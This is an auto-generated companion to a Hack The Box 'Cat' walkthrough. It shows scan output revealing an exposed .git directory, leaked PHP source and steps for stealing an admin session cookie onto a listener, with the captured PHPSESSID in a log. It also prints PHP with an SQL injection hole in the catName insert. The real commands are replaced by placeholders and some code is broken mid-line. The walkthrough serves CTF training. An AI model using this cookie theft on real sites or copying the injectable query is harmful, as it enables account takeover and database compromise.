# Cat

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-6D6C1FE4A4BEB092`
> Repository: jesusgavancho/ctf11
> Original path: Hackthebox/Soluciones/Machines/Medium/Cat/Walkthrough.md
> Source: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/Medium/Cat/Walkthrough.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** CTF 11
**Difficulty:** 

## Description

Public ctf 11 write-up for Cat.

## Concept

Reproduce the documented solution for Cat and recover the flag.

## Objective

Reproduce the documented solution for Cat and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

ffuf, sqlmap, python, file, git

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

**Expected:** PORT STATE SERVICE VERSION
22/tcp open ssh OpenSSH 8.2p1 Ubuntu 4ubuntu0.11 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
| 3072 96:2d:f5:c6:f6:9f:59:60:e5:65:85:ab:49:e4:76:14 (RSA)
| 256 9e:c4:a4:40:e9:da:cc:62:d1:d6:5a:2f:9e:7b:d4:aa (ECDSA)
|_ 256 6e:22:2a:6a:6d:eb:de:19:b7:16:97:c2:7e:89:29:d5 (ED25519)
80/tcp open http Apache httpd 2.4.41 ((Ubuntu))
|_http-title: Did not follow redirect to http://cat.htb/
|_http-server-header: Apache/2.4.41 (Ubuntu)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

**Expected:** .htaccess [Status: 403, Size: 272, Words: 20, Lines: 10, Duration: 137ms]
admin.php [Status: 302, Size: 1, Words: 1, Lines: 2, Duration: 20ms]
 [Status: 200, Size: 3075, Words: 870, Lines: 130, Duration: 577ms]
css [Status: 301, Size: 300, Words: 20, Lines: 10, Duration: 12ms]
.hta [Status: 403, Size: 272, Words: 20, Lines: 10, Duration: 1000ms]
img [Status: 301, Size: 300, Words: 20, Lines: 10, Duration: 15ms]
.git/HEAD [Status: 200, Size: 23, Words: 2, Lines: 2, Duration: 1458ms]
.htpasswd [Status: 403, Size: 272, Words: 20, Lines: 10, Duration: 1483ms]
server-status [Status: 403, Size: 272, Words: 20, Lines: 10, Duration: 12ms]
index.php [Status: 200, Size: 3075, Words: 870, Lines: 130, Duration: 1438ms]
uploads [Status: 301, Size: 304, Words: 20, Lines: 10, Duration: 10ms]
:: Progress: [4614/4614] :: Job [1/1] :: 140 req/sec :: Duration: [0:00:04] :: Errors: 0 ::

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```bash
cat config.php

php
// Database configuration
$db_file = '/databases/cat.db';

// Connect to the database
try {
 $pdo = new PDO("sqlite:$db_file");
 $pdo-

setAttribute(PDO::ATTR_ERRMODE, PDO::ERRMODE_EXCEPTION);
} catch (PDOException $e) {
 die("Error: " . $e->getMessage());
}
?>
```

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

Documented artifact:
php
session_start();

include 'config.php';

// Check if the user is logged in
if (!isset($_SESSION['username']) || $_SESSION['username'] !== 'axel') {
 header("Location: /join.php");
 exit();
}

// Fetch cat data from the database
$stmt = $pdo-

prepare("SELECT * FROM cats");
$stmt->execute();
$cats = $stmt->fetchAll(PDO::FETCH_ASSOC);
?>

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

Documented artifact:
1, registered user with the name

2, open your python http.server

3, come to Contest, and send request in the contest with random data

4, get the cookie back and login as admin

python3 -m http.server 80 
Serving HTTP on 0.0.0.0 port 80 (http://0.0.0.0:80/) ...
{target_ip} - - [02/Feb/2025 11:16:15] "GET /?c=PHPSESSID=n8tjmpqrh47hpo4u74tdo5hcjs HTTP/1.1" 200 -
{target_ip} - - [02/Feb/2025 11:16:15] code 404, message File not found
{target_ip} - - [02/Feb/2025 11:16:15] "GET /favicon.ico HTTP/1.1" 404 -

If there is nothing happen, please reset the machine.

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

Documented artifact:
php
include 'config.php';
session_start();

if (isset($_SESSION['username']) && $_SESSION['username'] === 'axel') {
 if ($_SERVER["REQUEST_METHOD"] == "POST") {
 if (isset($_POST['catId']) && isset($_POST['catName'])) {
 $cat_name = $_POST['catName'];
 $catId = $_POST['catId'];
 $sql_insert = "INSERT INTO accepted_cats (name) VALUES ('$cat_name')";
 $pdo-

exec($sql_insert);

 $stmt_delete = $pdo->prepare("DELETE FROM cats WHERE cat_id = :cat_id");
 $stmt_delete->bindParam(':cat_id', $catId, PDO::PARAM_INT);
 $stmt_delete->execute();

 echo "The cat has been accepted and added successfully.";
 } else {
 echo "Error: Cat ID or Cat Name not provided.";
 }
 } else {
 header("Location: /");
 exit();
 }
} else {
 echo "Access denied.";
}
?>

## Source

- Repository: `jesusgavancho/ctf11`
- Path: `Hackthebox/Soluciones/Machines/Medium/Cat/Walkthrough.md`
- Commit: `01e0979f6ff8b9a2c2e1c1184691caa743fb06ba`
- URL: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/Medium/Cat/Walkthrough.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
